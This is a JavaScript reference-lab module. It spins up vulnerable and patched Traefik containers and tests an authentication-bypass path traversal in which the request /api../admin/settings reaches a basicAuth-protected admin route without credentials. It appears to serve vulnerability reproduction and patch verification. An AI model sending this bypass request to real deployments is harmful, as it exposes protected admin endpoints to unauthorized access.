// Reference lab for Traefik GHSA-xf64-8mw2-4gr2 / CVE-2026-48020, on the REAL software.
// Traefik (official image, pinned by digest) routes PathPrefix(/api) through StripPrefix to a
// backend, and PathPrefix(/admin) to the same backend behind basicAuth. Vulnerable: traefik
// v3.6.17 (the newest published v3.6 image before the fix; there is no v3.6.18 image):
// /api../admin/settings matches the public router ("api.." is one ordinary segment, so the
// entry point's path sanitizer leaves it alone), StripPrefix removes "/api", and the leftover
// "../admin/settings" is normalized by Traefik itself, which forwards /admin/settings with no
// auth. Patched: traefik v3.6.19 (the same config, the fixed release), which answers 400.
// Needs Docker. Containers are labelled loid-reference=1 and removed on close.
import { spawnSync } from 'node:child_process';
import { createHash, randomBytes } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { client } from './_kit.mjs';

export const meta = { playbook: 'rewrite-prefix-traversal', requires: ['docker'] };
const IMAGES = {
  vulnerable: 'traefik@sha256:802adc80a7bb20a6766c9385c2ad547f0de98564cd20d31d0b6d8f726f906f66', // v3.6.17
  patched: 'traefik@sha256:317b5d7016fe727aa34aedb6ad63114b1968bfbe41ac793b919a18c4ecb6d8c9', // v3.6.19
  node: 'node@sha256:4e5e4d771c83a7427bf92fa7706b43a3bb0e0374ff2583319a4af2e46e05e694', // 22.23.5-alpine3.25
};

// the shared backend: answers on the path it receives (after StripPrefix for /api traffic)
const BACKEND = `
require('node:http').createServer((req, res) => {
  const p = new URL(req.url, 'http://backend').pathname;
  res.setHeader('content-type', 'application/json');
  if (p === '/status') return res.end(JSON.stringify({ page: 'public status', received: req.url }));
  if (p === '/admin' || p.startsWith('/admin/')) return res.end(JSON.stringify({ admin: true, secrets: 'REWRITE-ADMIN-MARKER', received: req.url }));
  res.statusCode = 404; res.end(JSON.stringify({ error: 'not found', received: req.url }));
}).listen(8080);`;

const docker = (...args) => {
  const r = spawnSync('docker', args, { encoding: 'utf8', timeout: 120_000 });
  if (r.status !== 0) throw new Error(`docker ${args[0]}: ${(r.stderr || r.stdout).trim().slice(0, 300)}`);
  return r.stdout.trim();
};

export async function start({ patched }) {
  const id = `loid-ref-rewrite-${randomBytes(4).toString('hex')}`;
  const password = randomBytes(12).toString('hex');
  const sha = createHash('sha1').update(password).digest('base64');
  const dynamic = [
    'http:',
    '  routers:',
    '    public:',
    '      rule: "PathPrefix(`/api`)"',
    '      entryPoints: [web]',
    '      middlewares: [strip-api]',
    '      service: app',
    '    admin:',
    '      rule: "PathPrefix(`/admin`)"',
    '      entryPoints: [web]',
    '      middlewares: [auth]',
    '      service: app',
    '  middlewares:',
    '    strip-api:',
    '      stripPrefix:',
    '        prefixes: ["/api"]',
    '    auth:',
    '      basicAuth:',
    `        users: ["ops:{SHA}${sha}"]`,
    '  services:',
    '    app:',
    '      loadBalancer:',
    '        servers:',
    '          - url: "http://app:8080"',
    '',
  ].join('\n');
  const dir = mkdtempSync(join(tmpdir(), 'loid-rewrite-'));
  writeFileSync(join(dir, 'dynamic.yml'), dynamic);
  const cleanup = () => {
    spawnSync('docker', ['rm', '-f', `${id}-proxy`, `${id}-app`], { stdio: 'ignore' });
    spawnSync('docker', ['network', 'rm', id], { stdio: 'ignore' });
    rmSync(dir, { recursive: true, force: true });
  };
  try {
    docker('network', 'create', '--label', 'loid-reference=1', id);
    docker('run', '-d', '--name', `${id}-app`, '--network', id, '--network-alias', 'app', '--label', 'loid-reference=1', IMAGES.node, 'node', '-e', BACKEND);
    docker('create', '--name', `${id}-proxy`, '--network', id, '--label', 'loid-reference=1', '-p', '127.0.0.1::80',
      patched ? IMAGES.patched : IMAGES.vulnerable,
      '--entryPoints.web.address=:80', '--providers.file.filename=/dynamic.yml', '--log.level=ERROR');
    docker('cp', join(dir, 'dynamic.yml'), `${id}-proxy:/dynamic.yml`);
    docker('start', `${id}-proxy`);
    const port = docker('port', `${id}-proxy`, '80/tcp').split('\n')[0].split(':').pop();
    const url = `http://127.0.0.1:${port}`;
    const http = client(url);
    for (let i = 0; ; i++) {
      try {
        if ((await http('GET', '/api/status')).status === 200) break;
      } catch {}
      if (i > 100) throw new Error('lab did not become ready');
      await new Promise((r) => setTimeout(r, 200));
    }
    return { url, password, close: async () => cleanup() };
  } catch (e) {
    cleanup();
    throw e;
  }
}

export async function verify(base, lab) {
  const http = client(base);
  const auth = { authorization: `Basic ${Buffer.from(`ops:${lab.password}`).toString('base64')}` };
  const pub = await http('GET', '/api/status');
  const admin = await http('GET', '/admin/settings');
  const withCreds = await http('GET', '/admin/settings', { headers: auth });
  // a plain dot-segment is resolved by the entry point before routing, so it hits the admin router
  const plainDots = await http('GET', '/api/../admin/settings');
  const hit = await http('GET', '/api../admin/settings');
  return {
    control:
      pub.status === 200 && pub.json?.received === '/status' &&
      admin.status === 401 && withCreds.status === 200 && plainDots.status === 401,
    controlEvidence: `/api/status ${pub.status} (backend got ${pub.json?.received}), /admin/settings ${admin.status}, with creds ${withCreds.status}, /api/../admin/settings ${plainDots.status}`,
    ok: hit.status === 200 && hit.text.includes('REWRITE-ADMIN-MARKER'),
    evidence: `/api../admin/settings → ${hit.status}${hit.json?.received ? ` (backend got ${hit.json.received})` : ''}`,
    steps: ['find-rewritten-prefix', 'baseline-control', 'traversal-variants', 'verify'],
  };
}
